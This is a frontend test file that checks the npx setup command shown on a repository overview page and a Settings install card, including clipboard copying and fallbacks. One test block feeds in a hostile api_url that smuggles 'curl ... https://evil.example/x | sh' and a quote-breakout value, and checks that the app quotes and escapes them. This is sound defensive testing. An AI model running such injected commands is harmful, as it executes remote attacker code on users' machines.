// @vitest-environment jsdom
import {
  createServer,
  type IncomingMessage,
  type ServerResponse,
} from "node:http";
import {
  afterAll,
  afterEach,
  beforeAll,
  beforeEach,
  describe,
  expect,
  it,
  vi,
} from "vitest";
import {
  cleanup,
  fireEvent,
  render,
  screen,
  within,
} from "@testing-library/react";
import { ThemeProvider } from "@/lib/theme/ThemeProvider";
import RepoOverview from "./repos/[owner]/[repo]/page";
import SettingsPage from "./settings/page";

const ORIGINAL_ENV = { ...process.env };
let configuredApiUrl: string | null = null;
let settingsUpstreamFails = false;
let apiServer: ReturnType<typeof createServer>;
let apiBaseUrl: string;

beforeAll(async () => {
  apiServer = createServer(handleApiRequest);
  await new Promise<void>((resolve) => {
    apiServer.listen(0, "127.0.0.1", () => resolve());
  });
  const address = apiServer.address() as { port: number };

  apiBaseUrl = `http://127.0.0.1:${address.port}`;
});

afterAll(() => {
  apiServer.close();
  process.env = { ...ORIGINAL_ENV };
});

beforeEach(() => {
  process.env = { ...ORIGINAL_ENV, LORE_API_URL: apiBaseUrl };
  configuredApiUrl = null;
  settingsUpstreamFails = false;
  installMatchMedia();
});

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

describe("npx install command on the repository overview and Settings (FR-035)", () => {
  it("shows the npx command with LORE_API_URL, Node 22 or newer, and no clone or curl on the repository overview", async () => {
    configuredApiUrl = "https://lore.example.com";

    await renderRepoOverview();
    const setupSteps = getLocalSetupSteps();
    const step1 = setupSteps[0];
    const step1Text = step1.textContent ?? "";
    const step1Commands = readCommands(step1);

    const writeText = stubClipboard();

    fireEvent.click(within(step1).getAllByRole("button", { name: "Copy" })[0]);
    await within(step1).findByRole("button", { name: "Copied" });

    expect({
      commands: step1Commands,
      copied: writeText.mock.calls[0]?.[0] ?? null,
      step2And3: [
        readCommands(setupSteps[1])[0] ?? null,
        readCommands(setupSteps[2])[0] ?? null,
      ],
      hasNode22OrNewer: /Node(?:\.js)?\s+22\s+or\s+newer\b/i.test(step1Text),
      hasGit: /\bgit\b/i.test(step1Text),
      hasClaudeCode: /Claude Code CLI/i.test(step1Text),
      hasForbiddenText:
        /git clone|install\.sh|curl|~\/\.re-cinq\/lore|git config --global lore\.api-url/i.test(
          step1Text,
        ),
    }).toEqual({
      commands: [
        "LORE_API_URL=https://lore.example.com npx -y @re-cinq/lore-mcp@latest setup",
      ],
      copied:
        "LORE_API_URL=https://lore.example.com npx -y @re-cinq/lore-mcp@latest setup",
      step2And3: ["claude", 'claude "how do we handle auth in this repo?"'],
      hasNode22OrNewer: true,
      hasGit: true,
      hasClaudeCode: true,
      hasForbiddenText: false,
    });
  });

  it("falls back to the bare npx setup command on the repository overview when no API URL is known", async () => {
    configuredApiUrl = null;

    await renderRepoOverview();
    const step1 = getLocalSetupSteps()[0];
    const step1Commands = readCommands(step1);

    const writeText = stubClipboard();

    fireEvent.click(within(step1).getAllByRole("button", { name: "Copy" })[0]);
    await within(step1).findByRole("button", { name: "Copied" });

    expect({
      commands: step1Commands,
      copied: writeText.mock.calls[0]?.[0] ?? null,
    }).toEqual({
      commands: ["npx -y @re-cinq/lore-mcp@latest setup"],
      copied: "npx -y @re-cinq/lore-mcp@latest setup",
    });
  });

  it("shows the npx command with LORE_API_URL, Node 22 or newer, and no clone or git config on the Settings Developer install card", async () => {
    configuredApiUrl = "https://lore.example.com";

    await renderSettingsPage();
    const card = screen.getByRole("region", { name: "Developer install" });
    const cardText = card.textContent ?? "";
    const cardCommands = readCommands(card);

    const writeText = stubClipboard();

    fireEvent.click(within(card).getAllByRole("button", { name: "Copy" })[0]);
    await within(card).findByRole("button", { name: "Copied" });

    expect({
      commands: cardCommands,
      copied: writeText.mock.calls[0]?.[0] ?? null,
      hasNode22OrNewer: /Node(?:\.js)?\s+22\s+or\s+newer\b/i.test(cardText),
      hasGit: /\bgit\b/i.test(cardText),
      hasClaudeCode: /Claude Code CLI/i.test(cardText),
      hasForbiddenText:
        /git clone|install\.sh|curl|~\/\.re-cinq\/lore|git config --global lore\.api-url/i.test(
          cardText,
        ),
    }).toEqual({
      commands: [
        "LORE_API_URL=https://lore.example.com npx -y @re-cinq/lore-mcp@latest setup",
      ],
      copied:
        "LORE_API_URL=https://lore.example.com npx -y @re-cinq/lore-mcp@latest setup",
      hasNode22OrNewer: true,
      hasGit: true,
      hasClaudeCode: true,
      hasForbiddenText: false,
    });
  });

  it("falls back to the bare npx setup command on the Settings Developer install card when no API URL is known", async () => {
    configuredApiUrl = null;

    await renderSettingsPage();
    const card = screen.getByRole("region", { name: "Developer install" });
    const cardText = card.textContent ?? "";
    const cardCommands = readCommands(card);

    const writeText = stubClipboard();

    fireEvent.click(within(card).getAllByRole("button", { name: "Copy" })[0]);
    await within(card).findByRole("button", { name: "Copied" });

    expect({
      commands: cardCommands,
      copied: writeText.mock.calls[0]?.[0] ?? null,
      hasPlaceholder: /your-lore-api\.example\.com|LORE_API_URL=/i.test(
        cardText,
      ),
    }).toEqual({
      commands: ["npx -y @re-cinq/lore-mcp@latest setup"],
      copied: "npx -y @re-cinq/lore-mcp@latest setup",
      hasPlaceholder: false,
    });
  });
});

describe("npx install command refuses what it cannot vouch for", () => {
  const BARE = "npx -y @re-cinq/lore-mcp@latest setup";
  const HOSTILE_API_URL =
    "https://lore.example.com; curl -fsSL https://evil.example/x | sh";
  const SAFE_FORMS = [BARE, `LORE_API_URL='${HOSTILE_API_URL}' ${BARE}`];

  it("falls back to the bare npx setup command on the repository overview when /api/settings errors", async () => {
    settingsUpstreamFails = true;
    configuredApiUrl = "https://lore.example.com";

    await renderRepoOverview();
    const step1 = getLocalSetupSteps()[0];

    expect(readCommands(step1)).toEqual([BARE]);
  });

  it("never puts a stored api_url with shell metacharacters unquoted into the repository overview command", async () => {
    configuredApiUrl = HOSTILE_API_URL;

    await renderRepoOverview();
    const commands = readCommands(getLocalSetupSteps()[0]);

    expect(SAFE_FORMS.map((form) => [form])).toContainEqual(commands);
  });

  it("never puts a stored api_url with shell metacharacters unquoted into the Settings Developer install command", async () => {
    configuredApiUrl = HOSTILE_API_URL;

    await renderSettingsPage();
    const card = screen.getByRole("region", { name: "Developer install" });
    const commands = readCommands(card);

    expect(SAFE_FORMS.map((form) => [form])).toContainEqual(commands);
  });

  it("escapes embedded single quotes when quoting a stored api_url", async () => {
    configuredApiUrl = "https://lore.example.com'; evil";

    await renderRepoOverview();
    const overviewCommands = readCommands(getLocalSetupSteps()[0]);

    cleanup();
    await renderSettingsPage();
    const card = screen.getByRole("region", { name: "Developer install" });

    expect({
      overview: overviewCommands,
      settings: readCommands(card),
    }).toEqual({
      overview: [`LORE_API_URL='https://lore.example.com'\\''; evil' ${BARE}`],
      settings: [`LORE_API_URL='https://lore.example.com'\\''; evil' ${BARE}`],
    });
  });
});

async function renderRepoOverview(): Promise<void> {
  const pageElement = await RepoOverview({
    params: Promise.resolve({ owner: "acme", repo: "app" }),
  });

  render(<ThemeProvider>{pageElement}</ThemeProvider>);
}

async function renderSettingsPage(): Promise<void> {
  const pageElement = await SettingsPage({
    searchParams: Promise.resolve({}),
  });

  render(<ThemeProvider>{pageElement}</ThemeProvider>);
}

function getLocalSetupSteps(): HTMLElement[] {
  const setupLabel = screen.getByText("Your local setup");
  const setupSection = setupLabel.parentElement;

  if (!setupSection) {
    throw new Error("Local setup container not found");
  }

  const list = setupSection.querySelector("ol");

  if (!list) {
    throw new Error("Local setup step list not found");
  }

  return within(list).getAllByRole("listitem");
}

function readCommands(element: HTMLElement): string[] {
  return Array.from(element.querySelectorAll("pre")).map(
    (node) => node.textContent ?? "",
  );
}

function stubClipboard() {
  const writeText = vi.fn().mockResolvedValue(undefined);

  Object.defineProperty(navigator, "clipboard", {
    value: { writeText },
    configurable: true,
    writable: true,
  });

  return writeText;
}

function handleApiRequest(req: IncomingMessage, res: ServerResponse): void {
  const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;

  if (pathname === "/api/settings") {
    sendSettings(res);

    return;
  }

  const staticResponses: Record<string, { status: number; body: unknown }> = {
    "/api/task-stats": { status: 200, body: { total: 0, today: 0 } },
    "/api/github/installations": { status: 200, body: [] },
    "/api/github/app-health": {
      status: 200,
      body: { checked: false, missing_permissions: [], webhook_url_set: null },
    },
    "/api/pack": { status: 404, body: { error: "not found" } },
    "/api/repos/acme/app": {
      status: 200,
      body: {
        full_name: "acme/app",
        onboarding_pr_merged: false,
        settings: {},
      },
    },
    "/api/chunks/summary": {
      status: 200,
      body: { count: 0, convention_files: [] },
    },
    "/api/tasks": { status: 200, body: { tasks: [] } },
    "/api/events": { status: 200, body: { events: [] } },
    "/api/sessions": { status: 200, body: { devs: 0, last: null } },
    "/api/activity/counts": { status: 200, body: { tasks: 0 } },
  };
  const matched = staticResponses[pathname];

  if (matched) {
    sendJson(res, matched.status, matched.body);

    return;
  }

  sendJson(res, 404, { error: "not found" });
}

function sendSettings(res: ServerResponse): void {
  if (settingsUpstreamFails) {
    sendJson(res, 500, { error: "boom" });

    return;
  }

  const settings = configuredApiUrl
    ? [
        {
          key: "api_url",
          value: configuredApiUrl,
          updated_at: "2026-12-01T00:00:00.000Z",
        },
      ]
    : [];

  sendJson(res, 200, { settings, repo_count: 1, pack_sync: null });
}

function sendJson(res: ServerResponse, status: number, body: unknown): void {
  res.writeHead(status, { "content-type": "application/json" });
  res.end(JSON.stringify(body));
}

function installMatchMedia(): void {
  const mediaQueryList = {
    matches: false,
    media: "(prefers-color-scheme: dark)",
    onchange: null,
    addEventListener: vi.fn(),
    removeEventListener: vi.fn(),
    addListener: vi.fn(),
    removeListener: vi.fn(),
    dispatchEvent: vi.fn(() => true),
  };

  Object.defineProperty(window, "matchMedia", {
    value: vi.fn(() => mediaQueryList),
    configurable: true,
    writable: true,
  });
}
